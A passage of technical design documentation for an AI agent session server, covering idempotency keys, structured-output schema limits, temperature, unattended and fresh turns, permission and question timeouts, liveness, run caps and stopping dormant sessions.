  its origin is no longer allowed. A keyed create whose attachments could
  not be stored sent nothing, so its key is cleared, as for a launch that
  failed.
- **A different request with a used key is 422**, `idempotency_key was
  already used with a different request`, at `body.idempotency_key`.
  Another sender reusing a key is a different request too, so an Agent
  Client token can never be answered with another caller's session.
  422 rather than 409 because nothing about the server's state would let
  the request through on a retry: the request itself is wrong for that
  key, as the IETF `Idempotency-Key` header draft also answers it, keeping
  409 for the case that is about state and passes with time (next).
- **Where the key lives and who decides.** A create's key and hash are
  on its session row, with a partial unique index on
  `(project_id, created_by, idempotency_key)`, and written by the
  session's own insert (`CreateSessionWithIdempotencyKey`, `ON
  CONFLICT DO NOTHING`): of two creates racing with one key, on one server
  or two, the second's insert waits for the first to commit and stores
  nothing, and it answers the first's session. A follow-up's are on
  its message row, with a partial unique index on
  `(session_id, idempotency_key)`. A session's messages are only
  ever accepted by the one run goroutine serving it (IMM-2129: a launch
  needs `ResumeSession`'s claim and no live harness of the
  session anywhere, and a run accepts follow-ups only in its drive
  loop), so that run decides at accept, in memory, against the messages it
  holds and those stored before it launched: the same key and hash
  answers that message, another hash is the 422. A repeat to a
  session not in flight here is answered from the stored message
  first; one in flight on another server whose message is not stored yet
  meets that server's live harness and is refused with the usual 409
  (`try again shortly`) without claiming the session, and its retry
  finds the message once stored.
- **The unique index is the backstop.** If an insert ever hits it, only a
  broken single-acceptor guarantee could have caused it; the message was
  already accepted and may have been sent, so it is stored **without** the
  key rather than lost, and the conflict is logged as an error.
- **A create's repeat waits for its first message.** The first message is
  stored by the run, at most one flush (250 ms) after the create answered,
  so a repeat that finds the session running without it (on another
  server) waits up to 10 seconds, then answers 409 `a request with this
  idempotency_key is still being processed; try again shortly`. One that
  finds the session ended without it (its server died in that
  window) answers **410 Gone** `the session this idempotency_key
  created never stored its first message, so it is not sent again; use a
  new key`, with the stable code `idempotency_key_lost` as the field
  error's message at `body.idempotency_key` (`IdempotencyLostCode`; the
  Go client's `ErrIdempotencyKeyLost` matches it with `errors.Is`). 410
  rather than 409 because it never passes with time: it answers so for as
  long as the key is kept, and whether the message reached the harness is
  unknown, so it is never sent twice. A create refused after its row was
  written (the server stopping before its harness could launch) clears its
  key, since nothing was sent.
- **A message holding a NUL is 422**, `message may not contain a NUL
  character`, at `body.message`, for a create and a follow-up, keyed or
  not, as `output_schema` refuses one. Postgres `text` cannot store a NUL,
  so the message's insert would fail after it was accepted, and its key
  with it.
- **A failed listing refuses the resume.** If the server cannot list the
  session's harnesses before it claims the session, the send is
  503 and nothing is claimed, so a run in flight on another server that
  the listing could not show is never fenced out.
- **What is not covered.** A follow-up's key is stored with its message,
  by the run's writer, within one flush (250 ms) of being accepted. Any
  failed insert of that message loses the message and its key from
  storage, though the harness may already have been sent it: the server
  dying inside the flush window, the database refusing the write, or the
  write being fenced. The run's own memory still answers a repeat while it
  serves the session, but once it has ended a retry with the key
  sends the message again. The same failure loses the message from the
  session's history today, keyed or not. One fencing case comes with
  every rollout: the new pod's startup `Sweep` marks a session still
  running on the old pod `interrupted` (its generation + 1), so the old
  pod's next keyed accept answers 200 but its flush is fenced and the key
  is lost; a retry after the old harness has gone resumes the session
  and sends the message again.
- **A request that ends after its message was accepted** (the caller's
  context cancelled, a proxy timeout) answers 503, but the message was
  accepted and keeps its key, so a retry with the key replays it.
- **Retention.** A key is kept for 7 days from its create or send
  (`idempotencyRetention`). After that every lookup ignores it, so a
  repeat is a new send and another request with it is not a 422; a create
  or follow-up that reuses it first clears it from the old row
  (`ExpireSessionKey`, `ExpireMessageKey`) so the new row can take
  it. The API clears expired keys at start and every hour
  (`sweepIdempotencyKeys`: both columns set to NULL, one `UPDATE` by age
  per table, safe from any number of replicas). The other repo moved its
  retention sweep into a CronJob (IMM-1844); this repo has no CronJob or
  sweep infrastructure, and lookups already ignore an expired key, so the
  sweep only keeps old keys from being stored for ever.

**Structured output** (IMM-2191, `server/structuredoutput.go`). Create and
`POST .../messages` take an optional `output_schema`, a JSON Schema the turn's
reply must match. Absent or `null` is an unstructured message, unchanged from
before. It is checked before anything is stored or sent (`parseOutputSchema`),
and a schema that fails is 422 with the detail `invalid output_schema` and a
field error at `body.output_schema`:

- it must be a JSON object (not an array, a string or a boolean schema), at
  most 64 KiB and at most 32 levels of nested objects and arrays;
- it must compile as JSON Schema, draft 2020-12 unless its `$schema` names
  another built-in draft, with
  [`santhosh-tekuri/jsonschema/v6`](https://github.com/santhosh-tekuri/jsonschema).
  Formats and content are not asserted: the schema is only compiled here;
- it may refer only to itself. The compiler's only loader refuses every
  URL, so a remote `$ref`, a `file:` or relative `$ref`, a `$dynamicRef` out
  of the document and an unknown `$schema` all answer 422 and the server
  never fetches a URL or reads a file for one. The library's default file
  loader is replaced, not merely unused. The JSON Schema metaschemas are
  built into the library and need no loading;
- what compiling it costs, here and in the harness, which compiles the same
  schema, is bounded (review of PR #102: a 1.4 KB schema whose `$defs` each
  apply the next one twice doubles per level). Its *weight*, each subschema
  counted once for every place a `$ref` uses it, plus its enum values and
  `required` names, is at most 2048. It may not refer to itself, nor use
  `$recursiveRef` or a `$dynamicRef` to a `$dynamicAnchor`. It has at most
  32 regular expressions (`pattern` values and `patternProperties` keys),
  each at most 256 bytes and 512 instructions compiled;
- each regular expression must mean the same in ECMA-262 (what JSON Schema
  specifies, with the `u` flag) and in RE2, because RE2 is what checks it
  (below; `server/schemaregex.go`, IMM-2195). The check is a whitelist of the
  syntax the two share. `\s`, `\S` and `.` are refused by name: ECMA-262's
  `\s` also matches `\v`, U+00A0, U+FEFF and the Unicode spaces, and its `.`
  also excludes `\r`, U+2028 and U+2029, so list the characters instead (for
  example `[ \t\n\r]`, `[^\n\r]`). Also refused: Go-only syntax (`(?i)`
  and other flags, `(?P<name>...)`, `\A`, `\z`, `\Q...\E`, octal and `\a`
  escapes, `[[:alpha:]]`, `\pL` without braces), a literal `]`, `{` or `}`
  (escape it), `x{,3}`, `[]` and `[^]`, an escape of a character that is not
  syntax (`\-` outside a class, `\@`), `\b` inside a class, a `-` in a
  class other than first, last or in a range, a class such as `\d` at the end
  of a range, and a quantifier after an assertion or another quantifier.
  `\p{...}` is allowed for the Unicode general categories by their short
  names (`\p{Lu}`). Lookaround and backreferences are refused as before,
  since Go cannot compile them, and so is a group name used twice
  (`(?<a>x)(?<a>y)`), which Go accepts and ECMA-262 does not. The 422 quotes
  the pattern, the character and the reason;
- in a schema with a regular expression, a `$ref` or `$dynamicRef` may not
  point through `oneOf`, `if`, `then`, `else`, `not`, `patternProperties`,
  `additionalProperties` or `unevaluatedProperties`, and no `$id`, `$anchor`
  or `$dynamicAnchor` may sit beneath one: the harness rewrites or removes
  those in the SDK's copy of the schema (below), where such a reference
  would point at nothing. Put the target in `$defs` instead;
- no string or key in it may hold a NUL character (`\u0000`), which Postgres
  `jsonb` cannot store.

The schema is stored compacted on the message (`session_messages.output_schema`,
migration 000017) and sent to the harness on the `Prompt` as
`output_schema`, a `google.protobuf.Struct` (see
[harness-contract.md](harness-contract.md)). When the turn completes, the
runner settles it (`settleStructuredTurn`) before it stores the event.
**Huddle does not check the value against the schema.** The harness's SDK
holds the reply to it (retrying, and giving up with
`TURN_FAILURE_STRUCTURED_OUTPUT_RETRIES`), except for its patterns, which the
harness checks itself after the reply (below), and a Go caller's own check is
`client.DecodeStructured`. Running a caller-supplied schema on the API was
measured in review round 2 at 200-800 MB for one check within any caps we
could set, against a 256 MiB pod; Huddle's job is to carry the value
safely:

| the turn | stored as |
|---|---|
| unstructured | as before; a `structured_output` or a `failure` the harness sent anyway is dropped, except a stop's (below) |
| structured, failed | failed with the harness's `error`, and `TURN_FAILURE_STRUCTURED_OUTPUT_RETRIES` if the harness said the SDK gave up matching the schema; any value, and any other `failure`, dropped |
| structured, succeeded with a value of at most 256 KiB as compact JSON and no NUL character | succeeded, the value on the message's `structured_output` and on the event, and no `failure` |
| structured, succeeded with no value, or one that is unreadable, larger or holds a NUL character | rewritten to failed with `TURN_FAILURE_STRUCTURED_OUTPUT_INVALID` and a reason; a harness that did not advertise `structured_output` gets a reason saying so |

`TURN_FAILURE_STRUCTURED_OUTPUT_INVALID` from a harness is kept on a failed
structured turn: it is how the harness says the reply did not match the
schema's patterns (below). On any other turn it is dropped like an unknown
value, so the stored event and the message always agree. A failed turn of
any kind keeps `TURN_FAILURE_STOPPED`, which the harness sends on every turn
its stop ended (IMM-2209); the server stores it as is when a person stopped
the session and rewrites it to `TURN_FAILURE_INTERRUPTED` when the
server ended the harness itself. A NUL in a turn's error is dropped too, since Postgres `jsonb` cannot
store it. A number in the value travels as a
`google.protobuf.Value`, a double, so an integer above 2^53 loses precision.

So a client never gets an unstructured reply where it asked for a structured
one. A failed structured turn is a failed turn like any other: the
message row records it and the session goes idle. The rewritten event
is a copy, so the hub's own tree never sees it. Each message read
(`GET .../sessions/{id}`, the send's answer) carries `output_schema`,
`structured_output`, `error` (why its turn failed, for every failed turn,
scrubbed of the credential like the events) and `failure`
(`structured_output_retries`, `structured_output_invalid`, `stopped`,
`interrupted` or empty), so a
client that missed the event stream can still read the reply. The stored
value is scrubbed of the credential like every event. It is agent output:
it is bounded in size, and nothing else about it is trusted, its match to
the schema included. The Claude harness runs a structured turn with the
SDK's structured output (IMM-2192; harnesses/claude/README.md, *Structured
output*), including what it costs and how it fails.

**Patterns are checked by RE2, after the reply** (IMM-2195). The Claude CLI
checks a reply with Ajv and JavaScript's backtracking `RegExp`, and one
pattern can cost minutes on one string: measured under Bun 1.3.9, `^\d*\d*\d*\d*x$`
on 800 digits took 37 s and unanchored `[a-z]+x` on 80,000 characters 7.1 s,
growing with the square of the length (the value may be 256 KiB). So the
harness gives the SDK the schema without its patterns (`pattern` and
`patternProperties` removed, and where one sits under `not`, `oneOf`, `if` or
`maxContains`, that construct loosened instead), and when the reply comes
back it checks it against the whole schema with Ajv on RE2 (re2js), whose
time is linear in the string. A reply that fails fails the turn:
`structured_output_invalid`, with an `error` naming where and why. **The SDK
cannot retry on a pattern mismatch**, since it never saw the pattern: a
client that wants another attempt sends the message again. Everything else
in the schema the SDK still holds the reply to, with its retries.

**Reply text** (IMM-2212, migration 000018, `turnReplies` in
`server/sessionrun.go`). When a message's turn succeeds, the runner
stores the turn's reply on the message row as `reply`: the text of the root
agent's last `Message` in that turn. Each message read carries it, so a
client gets the answer from `GET .../sessions/{id}` (the Go client's
`WaitForReply`, `SessionMessage.Reply`) without assembling it from the
events. `message` stays the user's prompt. The rules:

- A `Message` carries no turn id, so it counts toward the turn most recently
  started and not yet completed. A `Message` while no turn is open is no
  turn's reply. A prompt that never ran is failed under a turn of its own
  inside an open unprompted turn (harnesses/claude/README.md, *Failing a
  prompt that never ran*). That turn completes at once with no text, so the
  unprompted turn keeps its own.
- A root agent is one the run has not seen started with a parent, the same
  rule as the summary's `final_answer`, so a sub-agent's text never counts.
- A failed turn, or one with no text, has an empty `reply`. A structured
  message keeps its value in `structured_output`, and `reply` is whatever
  text the model sent with it.
- A prompt folded into a running turn completes under that turn's id after
  it and gets the same reply.
- The text is scrubbed of the credential, and NUL characters and invalid
  UTF-8 are dropped (Postgres `text` stores neither). The scrub finds a
  credential split by a NUL or another character a reader may drop, in the
  reply as in the events, the summary and every error (IMM-2216). It is cut at 256 KiB
  (`maxTurnReply`), ending in `...`. The events keep it whole.

Why the root's last `Message` and not the SDK's result text: the
`TurnCompleted` the harness sends carries no result text, only success,
error and the structured value (proto/huddle/harness/v1/harness.proto), so
the result is not on the wire. Adding it would change the harness
contract. For an ordinary turn the Claude SDK's `result` is the text of
the final assistant message, which the root's last `Message` already is
(unverified against every SDK ending, such as a turn that ends on
`max_turns`). One known edge: the Claude harness sends one `Message` per
text block (`harnesses/claude/src/mapper.ts`). So when one assistant
message holds two text blocks with nothing between them, only the second
is the reply.

**Temperature** (IMM-2219, `server/temperature.go`). A create or a message
may carry `temperature`, the sampling temperature for that message's turn;
absent means the provider's default, as before. It is a per-turn sampling
hint only: the session keeps its provider and model. It is stored on
the message (`session_messages.temperature`, migration 000023, table renamed in 000032, NULL
for none, checked from 0 to 2), shown as `temperature` on each message,
and sent to the harness as `Prompt.temperature`. The API answers 422 with
an error at `body.temperature` for a value outside the provider's range
(`temperatureRanges`: 0 to 2 for `ollama` and `openai_compatible`; the
schema's own 0 to 2 bound refuses anything wider first), for any value on
an `anthropic_api_key` provider, and for a harness that cannot set one
(`temperatureHarnesses`: only `claude-agent-sdk`). `litellm` and `deepseek`
providers cannot run a session at all (`LabEnv`), and are refused
the same way if they ever can. A message to an existing session is
checked against its provider as it is now (the same plan a resume uses),
whether it goes to a running harness, queues, or resumes one. The run
sends the temperature only to a harness whose `Hello` advertised
`Capabilities.temperature`: an older image would ignore the field, so a
message with a temperature that is due on one stops the session
failed, before it is sent, with the reason in `summary.errors`. It works
with `single_reply`, `unattended` and `output_schema`. How the Claude
harness honours it, and what a change of temperature costs there, is in
harnesses/claude/README.md, *Temperature*: in short, the turn's main
model calls carry it (other calls, such as a session title, are not
promised it), and a
change of temperature costs one more CLI start before the turn.

**Claude models take no temperature** (owner's decision, IMM-2219). An
`anthropic_api_key` provider refuses one with the 422 above, saying so.
Read statically from the Agent SDK 0.3.322 CLI: its table of models that
accept a temperature stops before `claude-opus-4-7` (`claude-3-*`, then
`claude-opus-4-0` to `claude-sonnet-4-6`), so every later model, Claude 5
included, takes none; and it sends one only with thinking off, which these
models do not allow. Sending it through the harness's extra body anyway
would go against the CLI's own table. For repeatable answers from Claude,
use `output_schema`.

**Unattended sessions** (IMM-2217, `server/sessionunattended.go`).
A create with `"unattended": true` runs the session with no tools and
nobody asked, for prompts that carry untrusted text (a scraped posting, a
CV). It is fixed for the session's life: the row's `unattended`
column (migration 000021), shown as `unattended` on the session, and
every later message, and every resume, runs the same way. A message body
has no such field (422). The launch sets `HUDDLE_UNATTENDED=1`
(`UnattendedEnv`) instead of `HUDDLE_ASK_PERMISSION`, and the Claude harness
then starts every query with no tools, no MCP server, sub-agent or skill,
prompts taken as written (no slash commands or `@path` expansion), and
permissions that deny rather than ask (harnesses/claude/README.md,
*Unattended sessions*). The server does not take the harness's word for it:

- a harness whose `Hello` does not advertise `Capabilities.unattended` is
  stopped before any message is sent, and the session fails with a
  reason in `summary.errors`;
- a `permission_requested` or `question_asked` is never stored or shown:
  the open message is completed as failed with `failure` `unattended_tool`,
  and the session is stopped (failed), since nobody is there to
  answer;
- a `tool_started` for any tool but `StructuredOutput` fails its turn, and
  so does a `StructuredOutput` that is not a structured turn's own reply
  (the message has no `output_schema`, or a sub-agent called it): the turn's `turn_completed` is stored
  as failed with `TURN_FAILURE_UNATTENDED_TOOL` and the message with
  `failure` `unattended_tool`, whatever the harness reported, and the
  session goes on.

A single-reply session (`single_reply`) that is also unattended ends
`failed`, not `stopped`, when its one turn failed for an ask or a tool
attempt, though that turn completed.

So the model answers from the message alone. A structured message
(`output_schema`) works the same under it. **Measured** on 2026-11-15
against the real bundled CLI 2.1.322 (Agent SDK 0.3.322), driven through
the harness's own `Runner` with its unattended options and a fake
Anthropic API on loopback (IMM-2224,
`harnesses/claude/probes/structured-output-unattended/`): the main model
request offered exactly one tool, `StructuredOutput` with the message's
schema as its `input_schema`; the scripted call ran without a denial; the
SDK result was `success` with `structured_output` `{"answer":"kumquat"}`;
and the harness's `TurnCompleted` carried it. With the normal tool set
the same turn offered 13 tools, `StructuredOutput` among them, and gave
the same result. A model that never calls the tool gets one
`[structured-output-enforce]` reminder from the CLI, then a `success`
result with no `structured_output`, which the harness fails as "ended a
structured turn without a structured reply".

**Fresh turns** (IMM-2221). A message to an existing session with
`"fresh": true` runs its turn with none of the session's earlier
turns: the agent sees that message plus the session's own setup (system
prompt, tools, model, unattended or not), and the harness stays warm. The
flag is explicit and never inferred: false, or the field left out,
continues the session. The create body has no `fresh` field, so a
create that sends one is a 422 (a new session has no history), and a
server older than this refuses it the same way rather than running the
turn with the history.

- **Side turn.** The harness runs a fresh prompt in its own SDK query under
  a new random session id, with no resume and `persistSession: false`, so
  the SDK writes no transcript for it. The next message that is not fresh
  resumes the session's own session (`HUDDLE_SESSION_ID`), as it
  stood before: it does not see the fresh message or its reply. Each fresh
  message is fresh on its own; two in a row do not see each other.
- **Never folded.** A fresh message is never pushed into a running turn
  (the IMM-2209 fold), and a plain one is never pushed into a fresh turn;
  each waits for the turn before it. It works with `output_schema` and in
  an unattended session.
- **Record.** The message row stores `fresh` (migration 000025), and the API's `ConversationMessage.fresh` shows it, on the send's answer and on
  GET. Prompt ids (`conv-<id>-<n>`), turn ids and events are as for any
  turn. The session view marks a fresh message with a `fresh` label.
- **Capability.** A harness says it runs fresh turns with the Hello's
  `fresh_turns`. A fresh message due to go to a harness that did not say
  so is never sent: the session fails with that reason (the send
  answers 502), because the harness would run it with the history. A
  queued fresh message keeps its flag across a relaunch.
- **Cost.** In the harness's fake SDK a fresh turn costs about 0.2 ms more
  than a plain one. With the real CLI it is one query closed and one
  started (a new CLI process) going in and again coming back; that is
  unmeasured here. The first fresh message after each relaunch that
  resumes the session (a message to an idle or interrupted one, or a
  queued message's auto-resume) can wait up to the harness's settle time
  (10 s), so a session that keeps going idle pays it again on every
  resume. One sent while the previous turn's background work runs waits
  for that work, with no bound by default (IMM-2201).
- **No memory either.** The SDK's auto-memory is kept per working
  directory, not per session, so the harness turns it off for a fresh
  turn's query; the session's own turns keep it as before.

**Permission prompts** (IMM-2011, `server/sessionpermissions.go`). Every
session launch and resume that is not unattended sets
`HUDDLE_ASK_PERMISSION=1` (`AskPermissionEnv`), so a tool call outside the harness's allowlist is held
for a person's decision rather than denied; a launch without it keeps
denying, since nobody is there to answer. A held call is stored as a
`permission_requested` event and listed in the live view, on its agent, as
`permission_requests` (`request_id`, `tool_name`, `input_json`,
`input_truncated`, `suggestions`, and `answered` once a decision is sent).
The answer body is `{allow, message?, suggestion_ids?}`: `message` is the deny
reason, given to the model verbatim; `suggestion_ids` picks offered rules to
apply for the rest of the session, and is sent only with an allow. Such a
rule lives in the harness process: it covers every later call of the
session, its sub-agents' included, whoever answers in the session, and
it is lost when the harness stops, as after a redirect or a restart, so a resumed
session prompts again (`harnesses/claude/README.md`). A Bash `prefix:*`
rule must name a subcommand (`git status:*`, not `git:*` or `git -c:*`),
because a one-word prefix lets most tools run any command from their
arguments. The
decision carries `answered_by` PERSON and the caller's subject. 409 means the
request is not pending: answered already, its agent `LOST` or ended, the
harness gone, or the session not in flight here; 503 means the send
failed and the request is still pending. The harness's `permission_resolved`
event, also stored, is the record of how it ended: its `outcome`, and the
answerer it echoes. `decidePermission` is the one place a decision is sent,
so the timeout below goes through the same checks. An answer is not a message: it goes to the open
turn the call belongs to, so it never queues.

**Prompt timeout** (IMM-2012, `server/heldcalls.go`; agent questions too,
IMM-2177, below). A prompt nobody answers
within `HUDDLE_PERMISSION_TIMEOUT` (a Go duration, default `10m`, at least
`10s` and below 2 hours, `settings.MaxPermissionTimeout`, which was the max
run until IMM-2201 removed it; the server refuses to start otherwise)
is denied: the decision carries `answered_by` TIMEOUT and no
answerer, the agent is told nobody answered within the timeout ("within 10 minutes"), and its turn goes on and
completes. Without it an ignored prompt would keep its turn open, and its
provider slot taken, for as long as the harness stays alive: there is no
max run since IMM-2201, only the provider's optional run cap. The live view gives each request's `expires_at`,
and the UI shows that time on the prompt and "Timed out" once the
`permission_resolved` event names TIMEOUT.

- **Where it runs.** Each session run sweeps its hub view every tenth of
  the timeout (at most every 5 seconds) and denies whatever is unanswered and
  past its deadline. It keeps no timer state, so a person's answer needs no
  cancelling and a resync needs no re-arming.
- **What it counts from.** The hub's own time when it first listed the request
  (`state.PermissionRequest.ListedAt`), not the harness's event time, so a
  harness that stamps no time, or a skewed clock, cannot move or remove it. A
  reconnect and its resync snapshot keep it.
- **A person and the timeout at once.** Both go through `decidePermission`,
  and the hub records the first answer under its lock, so exactly one
  decision is sent; the other gets 409 (`ErrNotPending`). If a decision is
  lost on a replaced stream, the resync lists the request unanswered again,
  and the next sweep, or a person, decides it again.
- **Scope.** One server-wide setting. It is not per project or per provider:
  the cost it bounds is a provider slot, and one operator runs this server, so
  a second knob would have nobody to tune it. A `LOST` agent's requests are not
  offered and cannot be answered, by a person or the timeout, until it is
  back; a turn whose agent keeps asking can still run until its provider's
  run cap, if it has one, or a person's stop, one timeout per ignored
  prompt.
- **Other held calls.** The sweep works on a generic held call, not on
  permission types. Agent questions take the same deadline (IMM-2177, see
  *Question timeout* below); another kind would need its own `heldCallKind`.

**Agent questions** (IMM-2015, IMM-2016, `server/sessionquestions.go`).
With `HUDDLE_ASK_PERMISSION` on, a Claude agent's `AskUserQuestion` call is
held for an answer instead of denied. It is stored as a `question_asked` event
and listed in the live view, on its agent, as `question_requests`
(`request_id`, `questions`, `answered`, `expires_at`). The UI shows it in the stream as a
carousel, one card per question: its options (radio buttons, or checkboxes
for `multi_select`), a field for your own answer, and None of these /
discuss. `POST .../questions/{requestID}` with
`{"answers": [{"selected": [...], "custom": "...", "discuss": true}, ...]}`,
one entry per question in order, answers it. The server checks each answer
against its question first (422): an option the question does not offer or
picked twice, more than one option or an option plus your own answer on a
single-choice question, discuss with an option, or an empty answer. The
answer then goes straight to the held call, never through the message queue.

- **Who may answer**: anyone with `AgentMessages: Create` in the project,
  the same permission as sending a message, since an answer is the user
  speaking to the agent. An Agent Client token may answer only sessions
  it started (others are 404 to it); a Project Agent Client token may answer
  any in the project.
- **One answer wins**: the hub records the answer under its lock before
  sending, so of two people answering at once exactly one gets 200 and the
  other 409, and a later or repeated answer is 409.
- **Discuss**: the model is given a fixed answer telling it the user wants
  to discuss the question before it continues, not to assume an answer, and
  to ask in its reply; a note typed with it is appended.
- **The record**: the harness's `question_answered` event, also stored, has
  each question's answer and the exact text the model got, and the answerer.
  Both events stay in the log, so a reload or a later visit shows the
  question and how it was answered. The display filters never hide either
  (see [user-settings.md](user-settings.md)).
- **Everyone sees it**: every viewer follows the session while it is
  live (the event stream, or a one second poll when it is unavailable, see
  *The UI follows the stream*), so a question, and an answer someone else
  gives, reach every open browser within about a second, with no refresh.
- **Question timeout** (IMM-2177, `server/heldcalls.go`): a question nobody
  answers within `HUDDLE_PERMISSION_TIMEOUT` is answered for nobody, on the
  same sweep as the prompt timeout and by the same rules (counted from the
  hub's `state.QuestionRequest.ListedAt`, kept across a resync). Without it
  an ignored question held its turn, and so its provider slot, until the 2
  hour deadline, which then ended the session `failed`. The answer goes
  through `answerQuestion`, so a person and the timeout at once still give
  exactly one answer (the loser's `errQuestionNotPending` is not logged as a
  failure). It has one bare discuss reply per question (the form of "no
  answer", which the reply checks accept) and `answered_by` TIMEOUT with no
  answerer. The Claude harness gives the model `TIMEOUT_ANSWER` for every
  question instead of the discuss text: nobody answered in time, do not
  assume an answer, go on without it if you can, otherwise say what you need
  to know and wait for the user's next message, and not to ask the same
  question again this turn. The turn then completes and the slot is
  released. A turn whose agent asks anyway can still run until its provider's
  run cap, if it has one, or a person's stop, one timeout per ignored question. The live view gives each question's `expires_at`,
  and the carousel shows that time on a pending question and "Timed out"
  once its `question_answered` names TIMEOUT.
- **One setting for both.** Questions share `HUDDLE_PERMISSION_TIMEOUT`
  rather than getting a renamed or second setting: the cost bounded is the
  same provider slot, and a rename would break every deployed value for no
  change in behaviour.

**Live state.** While a session is in flight here, its status
(`running` or `idle`), summary and messages come from the runner, not the row,
which lags by up to one flush (250 ms). Once it ends the stored row is final.

**Run time and liveness** (IMM-2201, `server/sessionrun.go`). A
session never times out by age while it is alive.

- **Alive** means the harness's messages keep arriving: any message counts,
  heartbeats included (the Claude harness beats every 3 s), and the hub's
  live view reads lost after 10 s without one (`state.DefaultLivenessTimeout`,
  docs/harness-contract.md rule 6). Whether the provider is making progress
  is not part of it: an agent whose provider retries for minutes is alive
  (the view shows the `ProviderError`).
- **Lost.** A harness that exits, or whose stream closes, ends the run at
  once, as before. One whose stream stays open while nothing arrives is
  caught by the runner reading the live view every 5 s: once it has read
  lost for 2 minutes (`defaultSessionLostTimeout`) the harness is
  stopped with the error "the harness stopped responding (nothing arrived
  for 2m0s) and was stopped" and `end_reason` `lost`. Mid-turn the turn
  cannot complete, so the session fails and what the agent never took
  in is not sent, as for any error. Between turns, including while a
  message only waits for a provider slot, it ends `idle` with its queued
  messages kept and resumes on its own to send them (IMM-2209).
- **No Hello.** Before Hello nothing above applies: the live view cannot
  read lost before any contact, and the idle timer is not armed. So every
  launch's harness has the runtime start deadline plus a minute (3 minutes
  by default) to say Hello. A resume that misses it is retried, as above. A
  first launch that misses it fails the session with `end_reason`
  `no_hello` and the error "the harness did not say Hello within <wait>
  and was stopped", and its first message is unqueued and counted as not
  sent.
- **Alive but stuck.** Nothing in Huddle stops a healthy harness that makes
  no progress: a message waiting for a provider slot that another
  session holds waits for as long as that slot is held (no relaunch
  every 2 hours any more), and a turn whose agent loops runs until a person
  stops it. The safety net for the second is the provider's run cap; a
  held call still times out after `HUDDLE_PERMISSION_TIMEOUT`, which frees
  its slot. In the Claude harness, a message that needs another reply format
  waits with no bound for the running query to go quiet (see
  harnesses/claude/README.md); the run cap times that wait too. With no cap
  set, both are bounded only by a person stopping the session.
- **The provider's run cap** (`run_cap_seconds` on the provider, migration
  000024; `GET`/`POST`/`PATCH /api/v1/orgs/{orgID}/providers`, the provider form in the
  UI). Null, the default, means no cap. When set (at least 60 seconds), it
  times the work open for the session's messages, one stretch at a
  time. While a message's turn is open, the stretch is that turn, from its
  `TurnStarted`; a message folded into the turn runs within it, and a
  follow-up the harness fails at once (its own turn starting and
  completing together), a sub-agent's turn or a repeated `TurnStarted`
  leaves the clock alone. While a message is sent but no turn of it is open
  (a structured message waiting for the running query to go quiet), the
  stretch runs from when that wait began. Messages queued behind a running
  turn are not timed separately, since that turn is. A turn the CLI starts
  on its own (no prompt id, a background task's notification) is no
  message's turn and is not timed. Work still running at the cap is
  stopped: the harness is
  stopped, the session fails with `end_reason` `run_cap` and the error
  "the provider's run cap of <cap> was reached", the turn's message (and
  any folded into it) fails, and a message the agent never took in is
  unqueued and counted in the summary's errors ("N queued message(s) were
  not sent"), never dropped silently. The cap is read when the harness
  launches, so a change applies from the next launch (a resume included), or from a restart of the session (IMM-2641, *Restart a session* below).

**Summary.** The runner stores a `LabRunSummary` JSON. The API serves
it as its own `ConversationSummary`: `prompts` is called `messages`, and
`end_reason` lists only the endings a session can have (`stopped`,
`idle_timeout` (legacy: no longer written since IMM-2638, but stored rows carry it), `interrupted` for a single-reply session a shutdown
ended before its turn completed, `lost`, `run_cap` and `no_hello`
(IMM-2201), `out_of_memory` (IMM-2619: the harness's container was killed at its
memory limit, `OOMKilled`; the summary's `errors` say the agent ran out of
memory), and `deadline` on rows stored before IMM-2201).

**Startup.** `serve` starts the API after the hub; starting first marks every
session a previous server left `running` as `interrupted` (or `failed`
when it is single-reply, IMM-2222, since nothing can resume it), at the next
generation, so that server's runs can no longer write to them. The sweep
runs before the hub's Cleanup deletes the previous server's harness pods
(IMM-2129): a run whose harness Cleanup kills mid-turn would otherwise write
`failed` before the sweep could fence it. On shutdown
`serve` waits for in-flight sessions to write their final status.

## Stop with no run (IMM-2466)

An idle session whose harness ended (a redirect, or the API
restarting, as every deploy does) stays stored `idle` so a message can resume
it, and a restart leaves a mid-turn one `interrupted`. Neither has a run on any
server, so `POST .../stop` used to answer 409 for them, which the UI read as
"Running on another server". Stop now handles a session with no run here
as Delete does (`stopDormant` in `server/sessions.go`):

- **Which statuses.** `idle` and `interrupted` are stopped: the row is marked
  `stopped` with `end_reason` `stopped` (the earlier counts kept) and its
  queued messages are unqueued as never sent, in one statement
  (`StopDormantSession`), so a stopped session never keeps one
  queued. Spent attachments then go in a second statement (the API has no
  transaction over its store; one that fails leaves only bytes no message
  names, which the next start's sweep or a delete removes). It can no longer
  be resumed. `running` and `queued` with no run here are in flight on
  another server and stay 409 `errRunningElsewhere` ("...try again shortly").
  `queued` is not stopped even with no harness listed, because a run waiting
  for a provider slot has no harness yet, so the listing cannot tell it from
  one a failed write left behind; the next start's sweep makes that one
  `interrupted`, and it stops then. `stopped` and `failed` are 409
  `errSessionEnded` ("the conversation has ended").
- **No harness up.** The same `liveHarnesses` check Delete makes: a harness
  still listed (an idle session on another server keeps its own) is 409
  `errDeleteHarnessLive` ("...try again shortly"); a listing error is 503.
- **Racing a resume.** Stop holds the resume mark (`holdResumeMark`, shared
  with Delete) across the checks and the write. A resume in progress here is
  waited for, and the run it launched is stopped like any other. A resume on
  another server claims the row first (`running`, the next generation), and
  `StopDormantSession` is fenced on the generation read and on the
  status, so whichever commits second finds nothing to do; the stop then
  answers 409 for what it finds (in flight elsewhere, or `errSessionBusy`
  "...try again" when the row moved but is still resumable). The write takes
  the next generation, as the sweep does, so a harness the listing missed can
  write nothing more.
- **Queued messages meanwhile.** While Stop (or Delete) holds the mark, a
  background resume of the session's queued messages (`resumeQueued`)
  finds it busy with no run here. That is retried after the runner's backoff
  rather than settled, since the stop may refuse and leave the session
  resumable; busy with a run here settles, as that run sends them.
- **Reading a 409.** Only the exact detail "the conversation has ended" is
  ended. Anything else, a 409 with no body included, is a stop that did not
  happen and is shown in the server's words as retryable. The UI reads the
  detail, not the listed status (`stopConflict` in
  `ui/src/lib/bulkActions.ts`, used by bulk Stop, the Activity panel and the
  session page).

## Repository workspace retention (IMM-3136)

